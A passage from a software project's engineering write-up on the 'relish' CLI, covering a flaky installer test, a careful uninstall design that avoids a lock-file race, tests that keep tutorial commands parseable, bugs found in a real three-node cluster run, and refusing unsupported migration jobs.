That test used to give the prompt ten seconds to appear, and on a Mac busy with other agents' builds it once didn't ([#1140](https://github.com/reliaburger/reliaburger/issues/1140)). The installer runs against a fake `uname` and `curl`, and each test wrote fresh copies into its own temporary directory. On macOS the first `exec` of a new file waits while `syspolicyd` assesses it, in a queue the whole host shares (Chapter 15 tells that story), so the ten seconds were really timing whatever else the host was launching. With three loops starting fresh copies of an 840 MB test binary beside it, the test failed 38 runs out of 40 with nothing at all on the terminal. Now the fake tools live in one directory per user, named after a hash of their contents, and a warm-up runs each once before any test waits. The wait itself counts work, not seconds: the test fails if the installer exits without asking, and a five-minute bound is there only for one that hangs. Under the same three loops it passed 40 of 40.

The last step is the quickstart's own "next:" message. Straight after installation your current shell still has the old `PATH`, so `relish status` would fail. `relish::install::invocation()` looks up `relish` on `PATH` the way a shell would, canonicalises both paths (resolving the link), and prints `relish` only if the lookup lands on the running executable. Otherwise it prints the full path, quoted for the shell if it contains a space.

### `relish uninstall`

A one-line install deserves a one-line way out. `relish local destroy` already removes a cluster; `relish uninstall` removes the rest: the CLI, its `~/.local/bin` link, the private Lima distribution in `tools/`, the guest images and binaries in `cache/`, and the managed Lima home.

The hard part is deciding what *not* to remove. `~/.reliaburger` is also where a server install keeps node data, and a saved context holds an administrator credential for a cluster that might still be running somewhere. So the module works from an allow-list: a handful of names the installer and the quickstart create, plus a link in `~/.local/bin` only if `read_link` says it points at our binary. Everything else under the home directory goes into the plan's `keep` list and gets printed, so you can see what stayed and why. `plan()` is a pure function of the directory tree, which makes it easy to test against a temporary home; `execute()` does the deleting.

Order matters too. While `clusters/` has a saved cluster, or the Lima home has a VM directory (Lima keeps `_config` and `_networks` beside one directory per VM), removing `tools/` would strand a running VM with no `limactl` to stop it. Uninstall refuses and names `relish local destroy`.

One file sat awkwardly between the two lists: `context.lock`. Every write of `context.json` takes an advisory lock (`File::try_lock`, which is `flock` underneath) on this sibling file, and `relish local destroy` deliberately leaves it behind. That looks like tidiness gone wrong, but deleting a lock file is a classic race. Process A opens `context.lock`; we unlink it; process B opens the same *path*, gets a brand-new file, and locks it. A then locks the old, nameless inode. Both believe they hold the lock. The Apple silicon qualification run for the 0.1.0 candidate flagged the leftover, because an uninstall that says it removes what the installer made and then leaves a file behind is a bug from the user's side of the screen.

So uninstall now removes the lock when no `context.json` is left for it to guard, and it does it the careful way: take the lock, check the context didn't reappear, unlink, release. The other half of the fix lives in `lock_context`. After locking, it compares the device and inode numbers of the file it holds (`File::metadata`) with whatever the path names now (`std::fs::symlink_metadata`), through the Unix-only `MetadataExt` trait. If they differ, or the path is gone, it refuses with "busy; retry" instead of trusting a lock nobody else can see. A saved context keeps its lock, since that's still in use.

Two small Rust details. `std::fs::remove_dir_all` doesn't follow a symbolic link at the top level, so if someone made `cache` a link to a directory they care about, we remove the link and not their files; a test proves it. And the binary deletes itself. On Unix that's fine: unlinking removes the name from the directory, and the kernel keeps the file's contents alive until the running process closes it.

The shape of the errors follows the rest of the crate: a `thiserror` enum, `UninstallError`, whose messages say what to do next, and a `#[from]` conversion into `RelishError` so the binary's `?` just works. `#[from]` generates the `From` impl that the `?` operator calls to convert one error type into another.

### The tour, twice

The homepage has a "Try it in five minutes" section, and the CLI has the same tour as a manual chapter, `docs/manual/08_five-minute-tour.md`. Why both? Because the quickstart ends in a terminal, and "now go back to the website" is exactly the kind of context switch that loses people. Setup's last lines now say `relish manual tour`, with the full path to `relish` if your shell can't find it yet.

`relish manual` had no way to open one chapter, so it gained an optional positional argument. Clap already had a subcommand in that position (`relish manual examples`); it tries subcommand names first, so `examples` still means the subcommand and anything else becomes the chapter. A parser test pins that down, because it's the sort of precedence rule that changes quietly in a refactor.

`find_chapter` takes what you typed and tries, in order: an exact short name (`chaos`), a part of exactly one short name (`tour`), and a part of exactly one title. Ambiguity is an error that lists every short name rather than a guess. The short name comes from the file name, with `split_once('_')` dropping the number: `split_once` returns an `Option` of the two halves around the first match, and `map_or(stem, |(_, rest)| rest)` means "the part after the underscore, or the whole stem if there isn't one". The reader gained `open_document`, which selects the chapter and gives the content pane the keyboard, so the arrow keys scroll the tour straight away.

### A tutorial that can't lie

A tutorial is documentation that people copy and paste, so every stale flag in it becomes someone's first error message. The homepage tour runs about a dozen `relish` commands, and nothing stopped us renaming one of them next month.

So each command on the page carries a `data-tour` attribute, and `tests/suite/website.rs` pulls them out (the chapter's ```` ```sh ```` blocks too) and runs each one through the real command-line parser. Not a copy of the parser: the compiled `relish` binary, started with `RELISH_PARSE_ONLY=1`, which makes `main` return straight after `Cli::parse()`. That's a two-line hook, and it means the test exercises exactly what users run, including clap's global options and value parsers. We could have moved the `Cli` struct into the library so a test could call `Cli::try_parse_from`, but that would mean reshuffling a 3,000-line file several people are editing at once, for no extra coverage.

The same test checks that the page and the chapter list the same commands, that `relish manual tour` resolves to the tour chapter, and that the Pages workflow publishes the demo manifest from `examples/kubernetes/`, the file CI imports, rather than a second copy that could drift.

Some tour commands describe features still being built: `relish apply -f` for Kubernetes YAML and `relish local stop NODE`. They sit in a `PENDING` list, and the test requires them to *fail* to parse. The day one starts parsing, the test fails and says to delete its entry. An exemption that turns itself into a failure can't quietly outlive its reason, which is the whole point of the exercise.

CI skips the Rust jobs for documentation-only changes, and until now the website counted as documentation. `scripts/ci/select-jobs.sh` now treats `docs/website/index.html` as code, for the same reason it already treats the manual as code: a test reads it.

### Running the tour for real

A parse test proves the commands exist. It doesn't prove they do what the sentence next to them claims. So before the homepage changed to lead with tracing, metrics and a latency fault, we ran every step on a real three-node cluster on an Apple-silicon laptop, timed it, and kept the output (`docs/qualification/2026-09-24-tour-transcript.md`). The first attempt didn't get past step three.

Here's what a real run found that thousands of unit and integration tests hadn't:

- **Status timed out while an image pulled.** runc holds an instance's lifecycle lock for its whole create, and the agent loop asked it for the PID of every instance, including ones still pulling. Two nodes stopped answering for 35 seconds, their reports went stale, and the leader moved all three frontends to the one node that already had the image. The loop no longer asks the runtime about an instance in `Pending` or `Preparing`: it has no process yet.
- **A rolling deploy never finished.** The leader answers a producer release with 202 until every node confirms the old endpoint's withdrawal. The deploy worker took the 202 as a failure, and the orchestrator retried with a whole new generation of replacements. The frontend passed generation 30. Now a 202 is a typed `ProducerRelease::Pending` and the worker asks again for up to 30 seconds.
- **Some withdrawals could never be confirmed.** That still didn't converge, because a new instance's first catalogue entry has no runtime execution yet, and the ledger recorded the entry's replacement (the same address, now with an execution) as a withdrawal. A withdrawal with no execution matches every execution at that address, so no node could ever confirm it while the address stayed published, and every release on that node waited forever. Learning a backend's execution is now not a withdrawal.
- **Three replicas looked like one.** Every node numbers its own replicas from 0, so the frontends were all `default__frontend-0`. `relish metrics` grouped by instance and reported one replica whose counter jumped between three. The key is now instance *and* node.
- **Losing one node moved all three frontends.** The leader re-planned the whole app, and a new leader that hadn't heard from node-2 yet counted its replica as lost too. Placements that still hold now stay put, and a live node the leader hasn't heard from yet keeps its replicas.
- **`wtf` said all was well with a node missing**, because a stopped node leaves the membership list. A council with quorum but a missing member is now a warning.

Every one of those has its own test now. The deeper lesson is about where the bugs were: not in any one component, but between them. The lock was correct, and so was the agent loop. So were the ledger and the catalogue, each on its own terms. Only a whole cluster, with real images, real timings and a leader that dies, puts them in the same room.

Two things still weren't pretty. While a node is down, nothing can release an address it might still route to, so a survivor that gains a replica keeps retrying its rolling replacement until the node returns (traffic is fine; the survivor already runs the new replicas). And a replica-count change was still a rolling redeploy on that node rather than "start one more". The 0.1.1 recording showed where that leads: node-1 rolled twice, node-2's healthy frontend was moved as well, and `relish inspect` listed five stopped leftovers. In 0.1.2 the agent starts only the added replicas, a suspect node keeps its placements, and the replacement goes to the survivor with the fewest replicas (Chapter 2, "Losing a node shouldn't move the survivors").

### Refusing jobs before their dependent apps

A migration declared with `run_before = ['app.web']` must run before the app is deployed. Lettuce used to parse the job, omit it from its desired-state diff, and report success after publishing the app. The missing piece is a durable identity connecting a Git revision to a job run, plus dispatch and recovery. Until those exist, the safe supported behaviour is an explicit refusal.

After validating the full configuration, `execute_sync` checks `git_config.job.is_empty()`. Any job, including a cron registration or a job-only tree, returns `SyncResult::Failure` before diffing or producing writes. Its error names the jobs and points to `relish apply` or `relish batch`. Apply the migration and dependent app together through the manual path so that `run_before` keeps its meaning.

The runner already records a failure without advancing `last_applied_commit`. The regression first syncs a real Git repository into a single-node Raft council, then commits an app revision, migration, namespace and permission together. It checks the failed history entry and the unchanged app, namespace, permission and applied SHA. Signed commits and repeated reconciliation are covered separately: trusted authorship does not make an unsupported job executable.
